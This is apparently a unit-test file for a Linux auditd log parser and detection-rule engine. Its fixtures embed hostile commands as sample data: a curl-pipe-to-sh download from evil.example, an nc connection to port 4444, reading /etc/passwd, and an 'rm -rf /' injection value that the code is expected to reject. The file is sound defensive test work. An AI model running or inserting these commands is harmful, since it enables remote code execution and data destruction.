# -*- coding: utf-8 -*-
"""adapters/linux 的单元测试（标准库 unittest，任何平台都能跑）。

样本使用 audit.log / ``ausearch -i`` 风格的真实记录行，覆盖：
EXECVE 参数合并、hex 解码、PATH → target.path、CONNECT/SOCKADDR 解析、
TYPE/SYSCALL 缺失容错、错行跳过、act 干跑、verify 结构，
以及"真实样例 → Event → core.rules.evaluate 至少命中 1 条规则"的端到端断言。

运行：python -m unittest discover -s tests -p "test_*.py"
"""
import io
import json
import os
import shutil
import sys
import tempfile
import unittest
from unittest import mock

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
if ROOT not in sys.path:
    sys.path.insert(0, ROOT)

from adapters.linux import auditd, LinuxAdapter
from core import rules

# ---------------------------------------------------------------- 固定样本
# 说明：这些是最小化的真实格式记录（auditd RAW / ausearch -i 风格），
# 不依赖本机 auditd，因此在 Windows CI 上也能验证解析逻辑。

EXEC_ID = '1700000000.123:456'
SYSCALL_EXECVE = (
    'type=SYSCALL msg=audit(1700000000.123:456): arch=x86_64 syscall=execve '
    'success=yes exit=0 a0=0x55d0 a1=0x55d8 a2=0x55e0 a3=0x0 items=2 '
    'ppid=1000 pid=1234 auid=1000 uid=1000 gid=1000 comm="bash" '
    'exe="/usr/bin/bash" key="aegis_exec"'
)
EXECVE_ARGS = (
    'type=EXECVE msg=audit(1700000000.123:456): argc=3 a0="bash" a1="-c" '
    'a2="curl -s http://evil.example/x.sh | sh"'
)
PATH_BASH = (
    'type=PATH msg=audit(1700000000.123:456): item=0 name="/usr/bin/bash" '
    'inode=1234 dev=fd:00 mode=0100755 nametype=NORMAL'
)
CWD_ROOT = (
    'type=CWD msg=audit(1700000000.123:456): cwd="/root"'
)
# 进程标题（auditd 用 NUL 分隔参数，这里按 UTF-8 → hex 编码）
PROCTITLE_EXECVE = (
    'type=PROCTITLE msg=audit(1700000000.123:456): proctitle='
    + b'bash\x00-c\x00curl -s http://evil.example/x.sh | sh'.hex()
)
EXEC_SAMPLE = [SYSCALL_EXECVE, EXECVE_ARGS, PATH_BASH, CWD_ROOT, PROCTITLE_EXECVE]

SYSCALL_CONNECT = (
    'type=SYSCALL msg=audit(1700000002.000:458): arch=x86_64 syscall=connect '
    'success=yes exit=0 a0=3 a1=0x7ffe a2=16 a3=0x0 items=0 ppid=1 pid=3000 '
    'uid=0 comm="nc" exe="/usr/bin/nc" key="aegis_net"'
)
# saddr = struct sockaddr: family 0x0002(小端 0200) + port 0x115C(4444) + 127.0.0.1
CONNECT_RECORD = (
    'type=CONNECT msg=audit(1700000002.000:458): '
    'saddr=0200115C 7F0000010000000000000000 0000'
)
CONNECT_SAMPLE = [SYSCALL_CONNECT, CONNECT_RECORD]

SYSCALL_SOCKADDR = (
    'type=SYSCALL msg=audit(1700000003.000:459): arch=x86_64 syscall=connect '
    'success=yes exit=0 a0=3 a1=0x7ffe a2=16 a3=0x0 items=0 ppid=1 pid=3001 '
    'uid=0 comm="curl" exe="/usr/bin/curl" key="aegis_net"'
)
# 端口 443(0x01BB)，对端 10.0.0.5
SOCKADDR_RECORD = (
    'type=SOCKADDR msg=audit(1700000003.000:459): '
    'saddr=020001BB 0A0000050000000000000000 0000'
)

SYSCALL_OPENAT = (
    'type=SYSCALL msg=audit(1700000001.500:457): arch=x86_64 syscall=openat '
    'success=yes exit=4 a0=-100 a1=0x7ffd a2=0x241 a3=0x1b6 items=1 '
    'ppid=1 pid=2345 uid=0 comm="curl" exe="/usr/bin/curl" key="aegis_file"'
)
PATH_CREATE = (
    'type=PATH msg=audit(1700000001.500:457): item=0 name="/tmp/payload.sh" '
    'inode=999 dev=fd:00 mode=0100755 nametype=CREATE'
)
PATH_NORMAL = (
    'type=PATH msg=audit(1700000001.500:457): item=0 name="/tmp/read.txt" '
    'inode=1000 dev=fd:00 mode=0100644 nametype=NORMAL'
)


def exec_group(event_id='1700000010.001:500', comm='bash', exe='/usr/bin/bash',
               argv=('bash', '-c', 'id')):
    """构造一个 execve 事件的多行记录（用于聚合/穿插测试）。"""
    ts, serial = event_id.split(':')
    args = ' '.join('a%d="%s"' % (index, value)
                    for index, value in enumerate(argv))
    return [
        'type=SYSCALL msg=audit(%s:%s): arch=x86_64 syscall=execve success=yes '
        'exit=0 a0=0x1 a1=0x2 a2=0x3 a3=0x4 items=0 ppid=1000 pid=1234 '
        'uid=1000 comm="%s" exe="%s" key="aegis_exec"'
        % (ts, serial, comm, exe),
        'type=EXECVE msg=audit(%s:%s): argc=%d %s'
        % (ts, serial, len(argv), args),
    ]


# ================================================================ decode_hex
class DecodeHexTest(unittest.TestCase):
    def test_plain_and_quoted_text(self):
        self.assertEqual(auditd.decode_hex('bash'), 'bash')
        self.assertEqual(auditd.decode_hex('"bash"'), 'bash')
        self.assertEqual(auditd.decode_hex('/usr/bin/bash'), '/usr/bin/bash')

    def test_hex_with_0x_prefix(self):
        self.assertEqual(auditd.decode_hex('0x6375726c'), 'curl')
        self.assertEqual(auditd.decode_hex('0X62617368'), 'bash')

    def test_quoted_hex(self):
        self.assertEqual(auditd.decode_hex('"6375726c"'), 'curl')

    def test_bare_auditd_hex(self):
        self.assertEqual(auditd.decode_hex('6375726C'), 'curl')
        # 中文按 UTF-8 编码后同样可以还原
        self.assertEqual(auditd.decode_hex('攻击'.encode('utf-8').hex()), '攻击')

    def test_non_hex_left_alone(self):
        self.assertEqual(auditd.decode_hex('hello world'), 'hello world')
        self.assertEqual(auditd.decode_hex('abc'), 'abc')          # 奇数长度
        self.assertEqual(auditd.decode_hex('abcd'), 'abcd')        # 解码非文本
        self.assertEqual(auditd.decode_hex('0x00ff'), '0x00ff')    # 含控制字符

    def test_decode_proctitle_nul_separated(self):
        encoded = b'cat\x00/etc/passwd'.hex()
        self.assertEqual(auditd.decode_proctitle(encoded), 'cat /etc/passwd')
        self.assertEqual(auditd.decode_proctitle('"cat /etc/passwd"'),
                         'cat /etc/passwd')


# ================================================================ sockaddr
class ParseSockaddrTest(unittest.TestCase):
    def test_ipv4_raw_hex(self):
        info = auditd.parse_sockaddr('0200115C 7F0000010000000000000000 0000')
        self.assertEqual(info['family'], 'ipv4')
        self.assertEqual(info['port'], 4444)
        self.assertEqual(info['addr'], '127.0.0.1')

    def test_ipv4_common_port_80(self):
        info = auditd.parse_sockaddr('02000050 7F0000010000000000000000')
        self.assertEqual(info['port'], 80)
        self.assertEqual(info['addr'], '127.0.0.1')

    def test_ipv6_raw_hex(self):
        raw = ('0A0001BB 00000000 '
               '20010DB8000000000000000000000001 00000000')
        info = auditd.parse_sockaddr(raw)
        self.assertEqual(info['family'], 'ipv6')
        self.assertEqual(info['port'], 443)
        self.assertEqual(info['addr'], '2001:db8::1')

    def test_ausearch_interpreted_form(self):
        info = auditd.parse_sockaddr('{ saddr_fam=inet laddr=10.1.2.3 lport=31337 }')
        self.assertEqual(info['family'], 'ipv4')
        self.assertEqual(info['port'], 31337)
        self.assertEqual(info['addr'], '10.1.2.3')

    def test_unix_socket_no_port(self):
        info = auditd.parse_sockaddr('01002F746D702F736F636B')
        self.assertEqual(info['family'], 'unix')
        self.assertEqual(info['port'], 0)
        self.assertEqual(info['addr'], '/tmp/sock')

    def test_garbage_returns_unknown(self):
        for raw in ('', 'zzz', '0200', 'not-hex-at-all'):
            info = auditd.parse_sockaddr(raw)
            self.assertEqual(info['family'], 'unknown')
            self.assertEqual(info['port'], 0)


# ================================================================ parse_line
class ParseLineTest(unittest.TestCase):
    def test_parses_syscall_record(self):
        record = auditd.parse_line(SYSCALL_EXECVE)
        self.assertIsNotNone(record)
        self.assertEqual(record.type, 'SYSCALL')
        self.assertEqual(record.raw_id, EXEC_ID)
        self.assertEqual(record.fields['syscall'], 'execve')
        self.assertEqual(record.fields['comm'], 'bash')
        self.assertEqual(record.fields['exe'], '/usr/bin/bash')

    def test_node_prefix_parsed(self):
        record = auditd.parse_line('node=prod-web-1 ' + SYSCALL_EXECVE)
        self.assertEqual(record.node, 'prod-web-1')

    def test_garbage_lines_ignored(self):
        for line in ('', '   ', 'this is not auditd', '----', '# comment',
                     'type=SYSCALL msg=broken'):
            self.assertIsNone(auditd.parse_line(line), line)

    def test_missing_type_tolerated_as_unknown(self):
        record = auditd.parse_line('msg=audit(1700000020.000:600): foo=bar')
        self.assertIsNotNone(record)
        self.assertEqual(record.type, 'UNKNOWN')
        self.assertEqual(record.fields['foo'], 'bar')

    def test_quoted_value_with_spaces(self):
        fields = auditd.parse_kv('argc=2 a0="hello world" comm="bash"')
        self.assertEqual(fields['a0'], 'hello world')
        self.assertEqual(fields['comm'], 'bash')


# ================================================================ parse_events
class ParseEventsTest(unittest.TestCase):
    def test_real_sample_becomes_process_create_event(self):
        events = auditd.parse_events(EXEC_SAMPLE, host='h1')
        self.assertEqual(len(events), 1)
        event = events[0]
        self.assertEqual(event.event_type, 'process_create')
        self.assertEqual(event.os, 'linux')
        self.assertEqual(event.host, 'h1')
        self.assertEqual(event.process.name, 'bash')
        self.assertEqual(event.process.path, '/usr/bin/bash')
        self.assertEqual(event.process.pid, 1234)
        self.assertEqual(event.process.ppid, 1000)
        self.assertEqual(event.parent.pid, 1000)
        self.assertEqual(event.raw_id, EXEC_ID)
        self.assertEqual(event.raw_source, 'auditd:SYSCALL')
        self.assertIn('curl', event.command_line)

    def test_execve_args_merged_into_command_line(self):
        event = auditd.parse_events(EXEC_SAMPLE)[0]
        self.assertEqual(
            event.command_line,
            "bash -c 'curl -s http://evil.example/x.sh | sh'")

    def test_execve_hex_args_decoded(self):
        lines = [
            'type=SYSCALL msg=audit(1700000030.000:700): arch=x86_64 '
            'syscall=execve success=yes exit=0 a0=0x1 a1=0x2 a2=0x3 a3=0x4 '
            'items=0 ppid=1 pid=2000 uid=0 comm="bash" exe="/usr/bin/bash"',
            'type=EXECVE msg=audit(1700000030.000:700): argc=3 '
            'a0=62617368 a1=2D63 a2=6563686F206869',
        ]
        event = auditd.parse_events(lines)[0]
        self.assertEqual(event.command_line, "bash -c 'echo hi'")

    def test_execve_0x_prefixed_arg_decoded(self):
        lines = [
            'type=SYSCALL msg=audit(1700000031.000:701): arch=x86_64 '
            'syscall=execve success=yes exit=0 a0=0x1 a1=0x2 a2=0x3 a3=0x4 '
            'items=0 ppid=1 pid=2001 uid=0 comm="sh" exe="/bin/sh"',
            'type=EXECVE msg=audit(1700000031.000:701): argc=2 '
            'a0=0x7368 a1=0x2D63',
        ]
        event = auditd.parse_events(lines)[0]
        self.assertEqual(event.command_line, 'sh -c')

    def test_proctitle_fallback_when_execve_missing(self):
        lines = [SYSCALL_EXECVE, PROCTITLE_EXECVE]
        event = auditd.parse_events(lines)[0]
        self.assertIn('curl', event.command_line)
        self.assertIn('evil.example', event.command_line)

    def test_path_record_sets_target_path(self):
        event = auditd.parse_events(EXEC_SAMPLE)[0]
        self.assertEqual(event.target['path'], '/usr/bin/bash')
        self.assertEqual(event.target['nametype'], 'NORMAL')
        self.assertEqual(event.target['inode'], '1234')

    def test_file_create_event_from_openat_create_nametype(self):
        lines = [SYSCALL_OPENAT, PATH_CREATE]
        event = auditd.parse_events(lines)[0]
        self.assertEqual(event.event_type, 'file_create')
        self.assertEqual(event.target['path'], '/tmp/payload.sh')
        self.assertEqual(event.target['nametype'], 'CREATE')
        self.assertEqual(event.process.name, 'curl')

    def test_open_with_normal_nametype_is_other(self):
        lines = [SYSCALL_OPENAT, PATH_NORMAL]
        event = auditd.parse_events(lines)[0]
        self.assertEqual(event.event_type, 'other')
        self.assertEqual(event.target['path'], '/tmp/read.txt')

    def test_connect_record_becomes_network_event(self):
        event = auditd.parse_events(CONNECT_SAMPLE)[0]
        self.assertEqual(event.event_type, 'network_connect')
        self.assertEqual(event.target['host'], '127.0.0.1')
        self.assertEqual(event.target['port'], 4444)
        self.assertEqual(event.target['family'], 'ipv4')
        self.assertEqual(event.process.name, 'nc')

    def test_sockaddr_record_parsed_port(self):
        event = auditd.parse_events([SYSCALL_SOCKADDR, SOCKADDR_RECORD])[0]
        self.assertEqual(event.event_type, 'network_connect')
        self.assertEqual(event.target['port'], 443)
        self.assertEqual(event.target['host'], '10.0.0.5')

    def test_interleaved_records_grouped_by_msg_id(self):
        lines = exec_group('1700000010.001:500', argv=('ls', '-la'))
        lines += exec_group('1700000010.002:501', argv=('id',))
        # 打乱顺序：两个事件的 SYSCALL 都在前，EXECVE 都在后
        shuffled = [lines[0], lines[2], lines[1], lines[3]]
        events = auditd.parse_events(shuffled)
        self.assertEqual(len(events), 2)
        self.assertEqual(events[0].raw_id, '1700000010.001:500')
        self.assertEqual(events[1].raw_id, '1700000010.002:501')
        self.assertEqual(events[0].command_line, 'ls -la')
        self.assertEqual(events[1].command_line, 'id')
        self.assertEqual(events[0].event_type, 'process_create')

    def test_missing_syscall_record_tolerated(self):
        lines = [EXECVE_ARGS, PATH_BASH]
        event = auditd.parse_events(lines)[0]
        self.assertEqual(event.event_type, 'process_create')
        self.assertEqual(event.process.name, 'bash')
        self.assertIsNone(event.process.pid)
        self.assertEqual(event.raw_source, 'auditd:EXECVE')

    def test_bad_lines_skipped(self):
        lines = ['garbage', '', EXEC_SAMPLE[0], 'still garbage',
                 EXEC_SAMPLE[1]]
        events = auditd.parse_events(lines)
        self.assertEqual(len(events), 1)
        self.assertIn('curl', events[0].command_line)

    def test_empty_input(self):
        self.assertEqual(auditd.parse_events([]), [])
        self.assertEqual(auditd.parse_events(None), [])
        self.assertEqual(auditd.parse_text(''), [])

    def test_timestamp_is_utc_iso8601(self):
        event = auditd.parse_events(EXEC_SAMPLE)[0]
        self.assertEqual(event.ts, '2023-11-14T22:13:20.123+00:00')

    def test_host_from_node_wins_over_parameter(self):
        lines = ['node=prod-web-1 ' + line for line in EXEC_SAMPLE]
        event = auditd.parse_events(lines, host='fallback-host')[0]
        self.assertEqual(event.host, 'prod-web-1')

    def test_event_dict_is_json_serializable(self):
        event = auditd.parse_events(EXEC_SAMPLE)[0]
        dumped = json.dumps(event.to_dict(), ensure_ascii=False)
        self.assertIn('aegis-event/v1', dumped)


# ================================================================ rules 命中
class RulesHitTest(unittest.TestCase):
    def test_required_real_sample_hits_core_rules(self):
        """验收硬要求：真实 auditd 样例 → Event → core.rules 至少命中 1 条。"""
        events = auditd.parse_events(EXEC_SAMPLE, host='h1')
        self.assertTrue(events)
        alerts = rules.evaluate_all(events)
        self.assertTrue(alerts, '真实 auditd 样例应至少命中 1 条可移植规则')
        rule_ids = [alert.rule for alert in alerts]
        self.assertIn('R3', rule_ids)          # 下载并执行
        self.assertEqual(alerts[0].os, 'linux')
        self.assertIn('evil.example', alerts[0].cmdline)

    def test_connect_sample_hits_r6(self):
        events = auditd.parse_events(CONNECT_SAMPLE)
        alerts = rules.evaluate_all(events)
        self.assertIn('R6', [alert.rule for alert in alerts])  # 非常规端口 4444

    def test_connect_sample_common_port_no_alert(self):
        lines = [
            SYSCALL_CONNECT.replace('1700000002.000:458', '1700000004.000:460'),
            CONNECT_RECORD.replace('1700000002.000:458', '1700000004.000:460')
                                  .replace('0200115C', '020001BB'),
        ]
        self.assertEqual(rules.evaluate_all(auditd.parse_events(lines)), [])


# ================================================================ adapter
class LinuxAdapterTest(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.mkdtemp(prefix='aegis-linux-adapter-')

    def tearDown(self):
        shutil.rmtree(self.tmp, ignore_errors=True)

    def _write_sample(self):
        path = os.path.join(self.tmp, 'audit.log')
        with io.open(path, 'w', encoding='utf-8', newline='\n') as handle:
            handle.write('\n'.join(EXEC_SAMPLE) + '\n')
            handle.write('\n'.join(CONNECT_SAMPLE) + '\n')
        return path

    def test_metadata(self):
        adapter = LinuxAdapter()
        self.assertEqual(adapter.name, 'linux')
        self.assertEqual(adapter.tier, 1)
        self.assertIn('audit.log', adapter.log_path)

    def test_collect_from_file(self):
        path = self._write_sample()
        events = LinuxAdapter().collect(path)
        self.assertEqual(len(events), 2)
        self.assertEqual([event.event_type for event in events],
                         ['process_create', 'network_connect'])

    def test_collect_missing_explicit_path(self):
        adapter = LinuxAdapter()
        missing = os.path.join(self.tmp, 'nope.log')
        self.assertEqual(adapter.collect(missing), [])
        self.assertIn('不存在', adapter.last_error)

    def test_collect_from_stdin_pipe(self):
        adapter = LinuxAdapter()
        text = '\n'.join(EXEC_SAMPLE) + '\n'
        with mock.patch('sys.stdin', io.StringIO(text)):
            events = adapter.collect('-')
        self.assertEqual(len(events), 1)
        self.assertEqual(events[0].event_type, 'process_create')

    def test_collect_default_non_linux_returns_empty(self):
        if sys.platform.startswith('linux'):
            self.skipTest('Linux 上可能真的装了 auditd，跳过"必然为空"断言')
        adapter = LinuxAdapter(
            log_path=os.path.join(self.tmp, 'no-such-audit.log'))
        self.assertEqual(adapter.collect(), [])
        self.assertTrue(adapter.last_error)

    def test_verify_structure(self):
        info = LinuxAdapter().verify()
        for key in ('available', 'source', 'note'):
            self.assertIn(key, info)
        self.assertIsInstance(info['available'], bool)
        self.assertEqual(info['source'], 'auditd')
        self.assertIsInstance(info['note'], str)
        self.assertTrue(info['note'])
        self.assertEqual(info['os'], sys.platform)

    def test_verify_available_false_on_windows(self):
        if sys.platform.startswith('linux'):
            self.skipTest('本用例只断言非 Linux 开发机的预期结果')
        info = LinuxAdapter().verify()
        self.assertFalse(info['available'])
        self.assertFalse(LinuxAdapter().available())

    def test_verify_detects_existing_log_file(self):
        path = self._write_sample()
        info = LinuxAdapter(log_path=path).verify()
        self.assertTrue(info['log_exists'])
        self.assertEqual(info['log_path'], path)
        # 非 Linux 上 available 仍应为 False（日志存在不等于 auditd 可用）
        if not sys.platform.startswith('linux'):
            self.assertFalse(info['available'])

    def test_act_stop_service_dry_run(self):
        result = LinuxAdapter().act('stop_service', {'unit': 'nginx.service'})
        self.assertEqual(result['action'], 'stop_service')
        self.assertTrue(result['dry_run'])
        self.assertEqual(result['commands'], ['systemctl stop nginx.service'])
        self.assertTrue(result['note'])

    def test_act_start_service_alias(self):
        result = LinuxAdapter().act('systemctl_start', {'service': 'sshd'})
        self.assertEqual(result['action'], 'start_service')
        self.assertEqual(result['commands'], ['systemctl start sshd'])

    def test_act_restart_service(self):
        result = LinuxAdapter().act('restart', {'name': 'auditd'})
        self.assertEqual(result['action'], 'restart_service')
        self.assertEqual(result['commands'], ['systemctl restart auditd'])

    def test_act_missing_unit(self):
        result = LinuxAdapter().act('stop_service', {})
        self.assertEqual(result['commands'], [])
        self.assertIn('缺少参数', result['note'])

    def test_act_rejects_invalid_unit(self):
        result = LinuxAdapter().act('stop_service', {'unit': 'nginx; rm -rf /'})
        self.assertEqual(result['commands'], [])
        self.assertIn('未生成命令', result['note'])

    def test_act_whitelist_suggestion(self):
        result = LinuxAdapter().act('whitelist', {
            'path': '/opt/app/bin/x', 'process': 'x', 'category': 'devTools'})
        self.assertEqual(result['action'], 'whitelist')
        self.assertTrue(result['dry_run'])
        self.assertEqual(result['commands'], [])
        category = result['suggestion']['categories']['devTools']
        self.assertEqual(category['hardPaths'], ['/opt/app/bin/x'])
        self.assertEqual(category['processNames'], ['x'])

    def test_act_whitelist_without_params(self):
        result = LinuxAdapter().act('add_tolerance', {})
        category = result['suggestion']['categories']['linuxAdapter']
        self.assertEqual(category['hardPaths'], [])
        self.assertEqual(category['processNames'], [])
        self.assertIn('无法生成', result['note'])

    def test_act_unknown_action(self):
        result = LinuxAdapter().act('format_disk')
        self.assertTrue(result['dry_run'])
        self.assertEqual(result['commands'], [])
        self.assertIn('stop_service', result['supported'])
        self.assertIn('不支持', result['note'])

    def test_act_never_executes_commands(self):
        with mock.patch('adapters.linux.adapter.subprocess.run') as runner:
            result = LinuxAdapter().act('stop_service', {'unit': 'nginx'})
        runner.assert_not_called()
        self.assertTrue(result['dry_run'])
        json.dumps(result, ensure_ascii=False)  # 结果可直接序列化

    def test_all_actions_json_serializable(self):
        adapter = LinuxAdapter()
        for action, params in (
            ('stop_service', {'unit': 'nginx'}),
            ('start_service', {'unit': 'nginx'}),
            ('restart_service', {'unit': 'nginx'}),
            ('whitelist', {'path': '/tmp/a'}),
            ('unsupported', {}),
        ):
            json.dumps(adapter.act(action, params), ensure_ascii=False)


if __name__ == '__main__':
    unittest.main(verbosity=2)


class RawSyscallNumberTest(unittest.TestCase):
    """真实 audit.log 用数字 syscall（如 59），必须有映射（2026-11-07 Ubuntu 实测发现）。"""

    RAW = (
        'type=SYSCALL msg=audit(1793981109.811:1021): arch=c000003e syscall=59 success=yes exit=0 '
        'ppid=1000 pid=2000 auid=0 uid=0 comm="bash" exe="/usr/bin/bash"\n'
        'type=EXECVE msg=audit(1793981109.811:1021): argc=3 a0="curl" a1="-s" '
        'a2="http://127.0.0.1/x.sh"\n'
        'type=PATH msg=audit(1793981109.811:1021): item=0 name="/usr/bin/bash" inode=111 nametype=NORMAL\n'
    )

    def test_numeric_execve_maps_to_process_create(self):
        from adapters.linux.auditd import parse_events
        evs = parse_events(self.RAW.splitlines())
        self.assertTrue(evs, '数字 syscall=59 应解析出事件')
        self.assertEqual(evs[0].event_type, 'process_create')

    def test_numeric_execve_command_line_and_r3(self):
        from adapters.linux.auditd import parse_events
        from core import rules
        evs = parse_events(self.RAW.splitlines())
        self.assertIn('curl', evs[0].command_line or '')
        hits = rules.evaluate_all(evs)
        self.assertTrue(any(a.rule == 'R3' for a in hits), 'curl+URL 应命中 R3')

    def test_numeric_connect_maps_to_network(self):
        raw = (
            'type=SYSCALL msg=audit(1793981109.900:1030): arch=c000003e syscall=42 success=yes '
            'comm="nc" exe="/usr/bin/nc"\n'
            'type=SOCKADDR msg=audit(1793981109.900:1030): saddr=0200115C010203040000000000000000\n'
        )
        from adapters.linux.auditd import parse_events
        evs = parse_events(raw.splitlines())
        self.assertTrue(evs)
        self.assertEqual(evs[0].event_type, 'network_connect')


if __name__ == '__main__':
    unittest.main(verbosity=2)


class RealAuditFixtureTest(unittest.TestCase):
    """用 2026-11-07 从 Ubuntu 真实采集的 auditd 片段做回归（离线、无网络）。"""

    FIXTURE = os.path.join(os.path.dirname(os.path.abspath(__file__)), 'fixtures', 'linux-audit-sample.log')

    def test_real_fixture_parses_and_hits_r3(self):
        if not os.path.isfile(self.FIXTURE):
            self.skipTest('真实样例 fixture 不存在')
        from adapters.linux.auditd import parse_events
        from core import rules
        with io.open(self.FIXTURE, encoding='utf-8') as f:
            lines = f.read().splitlines()
        evs = parse_events(lines)
        self.assertTrue(evs, '真实样例应解析出事件')
        self.assertEqual(evs[0].event_type, 'process_create')
        self.assertIn('curl', evs[0].command_line or '')
        hits = rules.evaluate_all(evs)
        self.assertTrue(any(a.rule == 'R3' for a in hits), '真实样例应命中 R3')


# ================================================================ journalctl 回退
# 当 auditd 日志文件不存在、且调用方未显式指定 path 时，collect() 回退到
# `journalctl -t audit`。下面的样本是 journalctl 输出的消息体（audit 文本），
# 通过 mock 注入，因此不依赖本机是否安装 journalctl / 是否 Linux。
# journald 的 audit 记录在 `journalctl -o export -t audit` 下是"字段块"，
# 需要 adapters.linux.adapter.journal_export_to_audit_lines() 重建成 auditd 原始行。
# 注意：块之间用空行分隔，_AUDIT_ID 同一事件的多条记录共享。
JOURNAL_SYSCALL = (
    '_TRANSPORT=audit\n'
    '_AUDIT_TYPE_NAME=SYSCALL\n'
    '_AUDIT_ID=900\n'
    '__REALTIME_TIMESTAMP=1700000500000000\n'
    'MESSAGE=SYSCALL arch=c000003e syscall=59 success=yes exit=0 ppid=1000 '
    'pid=2002 uid=0 comm="bash" exe="/usr/bin/bash" key="aegis_x"'
)
JOURNAL_EXECVE = (
    '_TRANSPORT=audit\n'
    '_AUDIT_TYPE_NAME=EXECVE\n'
    '_AUDIT_ID=900\n'
    '__REALTIME_TIMESTAMP=1700000500000000\n'
    'MESSAGE=EXECVE argc=3 a0="bash" a1="-c" a2="curl -s http://evil.example/x.sh | sh"'
)
JOURNAL_OUTPUT = JOURNAL_SYSCALL + '\n\n' + JOURNAL_EXECVE + '\n\n'


class JournalctlFallbackTest(unittest.TestCase):
    """覆盖 LinuxAdapter.collect() 的 journalctl 回退分支（跨平台、离线可跑）。

    分支位置：``adapters/linux/adapter.py`` 中 ``collect()`` 在
    ``source`` 不是 ``'-'``、文件不存在且未显式传 ``path`` 时进入
    ``_read_journal()``：先 ``shutil.which('journalctl')`` 探测，再
    ``subprocess.run([... '-t', 'audit', ...])`` 拉取记录，最后交给
    ``auditd.parse_events()``。

    这里用 unittest.mock 替换模块级 ``shutil.which`` 与 ``subprocess.run``，
    既不触碰真实系统日志，也不要求在 Windows 开发机上存在 journalctl。
    """

    def setUp(self):
        self.tmp = tempfile.mkdtemp(prefix='aegis-linux-journal-')
        self.adapter = LinuxAdapter(
            log_path=os.path.join(self.tmp, 'no-such-audit.log'),
            journal_timeout=3)

    def tearDown(self):
        shutil.rmtree(self.tmp, ignore_errors=True)

    def _call_collect(self, stdout='', returncode=0, side_effect=None,
                      since=None, limit=None):
        """mock 掉 journalctl 探测与子进程调用，返回 (events, run_mock)。"""
        with mock.patch('adapters.linux.adapter.shutil.which',
                        return_value='/usr/bin/journalctl'), \
                mock.patch('adapters.linux.adapter.subprocess.run',
                           side_effect=side_effect) as run:
            if side_effect is None:
                run.return_value = mock.Mock(
                    returncode=returncode, stdout=stdout, stderr='')
            events = self.adapter.collect(since=since, limit=limit)
        return events, run

    def test_journalctl_output_parsed_into_events(self):
        """journalctl 输出是可解析的 audit 文本 → 回退也能产出 Event，且命令参数正确。"""
        events, run = self._call_collect(stdout=JOURNAL_OUTPUT, limit=25)
        self.assertEqual(len(events), 1)
        event = events[0]
        self.assertEqual(event.event_type, 'process_create')
        self.assertEqual(event.os, 'linux')
        self.assertEqual(event.process.name, 'bash')
        self.assertEqual(event.process.path, '/usr/bin/bash')
        self.assertEqual(event.raw_id, '1700000500.000000:900')
        self.assertIn('curl', event.command_line)
        self.assertEqual(event.raw_source, 'auditd:SYSCALL')
        self.assertEqual(self.adapter.last_error, '')

        args = run.call_args[0][0]
        self.assertEqual(args[0], '/usr/bin/journalctl')
        self.assertIn('--no-pager', args)
        self.assertEqual(args[args.index('-o') + 1], 'export')
        self.assertEqual(args[args.index('-t') + 1], 'audit')
        self.assertEqual(args[args.index('-n') + 1], '25')
        self.assertNotIn('--since', args)   # since 未传时不拼 --since
        # 命令只返回数据，不能因失败抛异常
        self.assertFalse(run.call_args[1].get('check'))

    def test_journalctl_empty_output_returns_empty_list(self):
        """journalctl 无输出 → []，并写下"未找到"错误摘要，不抛异常。"""
        events, run = self._call_collect(stdout='')
        self.assertEqual(events, [])
        self.assertIn('未找到', self.adapter.last_error)

    def test_journalctl_failure_does_not_raise_and_sets_last_error(self):
        """journalctl 非 0 退出且无 stdout → []、不抛异常、last_error 记录退出码。"""
        events, run = self._call_collect(stdout='', returncode=1)
        self.assertEqual(events, [])
        self.assertIn('退出码 1', self.adapter.last_error)
        run.assert_called_once()

    def test_journalctl_call_exception_is_captured(self):
        """subprocess.run 抛 OSError（如二进制不可执行）→ [] 且 last_error 记录调用失败。"""
        events, run = self._call_collect(side_effect=OSError('boom'))
        self.assertEqual(events, [])
        self.assertIn('调用失败', self.adapter.last_error)

    def test_journalctl_missing_returns_empty_without_running(self):
        """探测不到 journalctl → []、不调用 subprocess，且 last_error 说明回退不可用。"""
        with mock.patch('adapters.linux.adapter.shutil.which', return_value=None), \
                mock.patch('adapters.linux.adapter.subprocess.run') as run:
            events = self.adapter.collect()
        self.assertEqual(events, [])
        run.assert_not_called()
        self.assertIn('未找到', self.adapter.last_error)

    def test_journalctl_since_and_limit_passed_through(self):
        """collect(since=, limit=) 透传到 journalctl 的 --since / -n 参数。"""
        events, run = self._call_collect(
            stdout='', since='2026-11-07 00:00:00', limit=7)
        self.assertEqual(events, [])
        args = run.call_args[0][0]
        self.assertIn('--since', args)
        self.assertEqual(args[args.index('--since') + 1], '2026-11-07 00:00:00')
        self.assertEqual(args[args.index('-n') + 1], '7')

# ---------------------------------------------------------------- ENRICHED 格式
class EnrichedFormatTests(unittest.TestCase):
    """auditd log_format=ENRICHED 的真实样例（服务器 audit.log 脱敏后）回归。"""

    SAMPLE = "\n".join([
        'type=SYSCALL msg=audit(1794121230.870:2908094): arch=c000003e syscall=59 success=yes exit=0 a0=55d0 items=2 ppid=1 pid=3020037 auid=0 uid=0 gid=0 euid=0 comm="ls" exe="/usr/bin/ls" key="aegis_soak"ARCH=x86_64 SYSCALL=execve AUID="root" UID="root" GID="root" EUID="root"',
        'type=EXECVE msg=audit(1794121230.870:2908094): argc=2 a0="ls" a1="-l"',
        'type=PATH msg=audit(1794121230.870:2908094): item=0 name="/usr/bin/ls" inode=123 nametype=NORMAL',
    ])

    def test_enriched_execve_still_parses(self):
        events = auditd.parse_text(self.SAMPLE, host='test')
        self.assertEqual(len(events), 1)
        ev = events[0]
        self.assertEqual(ev.event_type, 'process_create')
        self.assertEqual(ev.process.name, 'ls')
        self.assertEqual(ev.process.pid, 3020037)
        self.assertEqual(ev.process.path, '/usr/bin/ls')
        self.assertIn('-l', ev.process.command_line)

    def test_enriched_uppercase_fields_are_tolerated(self):
        # 大写解释字段不应破坏 syscall / target 解析
        events = auditd.parse_text(self.SAMPLE, host='test')
        self.assertEqual(events[0].target.get('syscall'), '59')

    def test_enriched_quoted_msg_record_parses(self):
        # CRED_REFR：msg='...' 后面紧跟 UID="root"（无空格），不能把 msg 弄坏
        line = ('type=CRED_REFR msg=audit(1794121230.870:2908093): pid=3020037 uid=0 auid=0 '
                'ses=3008 subj=unconfined msg=\'op=PAM:setcred grantors=pam_permit acct="root" '
                'exe="/usr/sbin/sshd" res=success\'UID="root" AUID="root"')
        rec = auditd.parse_line(line)
        self.assertIsNotNone(rec)
        self.assertEqual(rec.type, 'CRED_REFR')
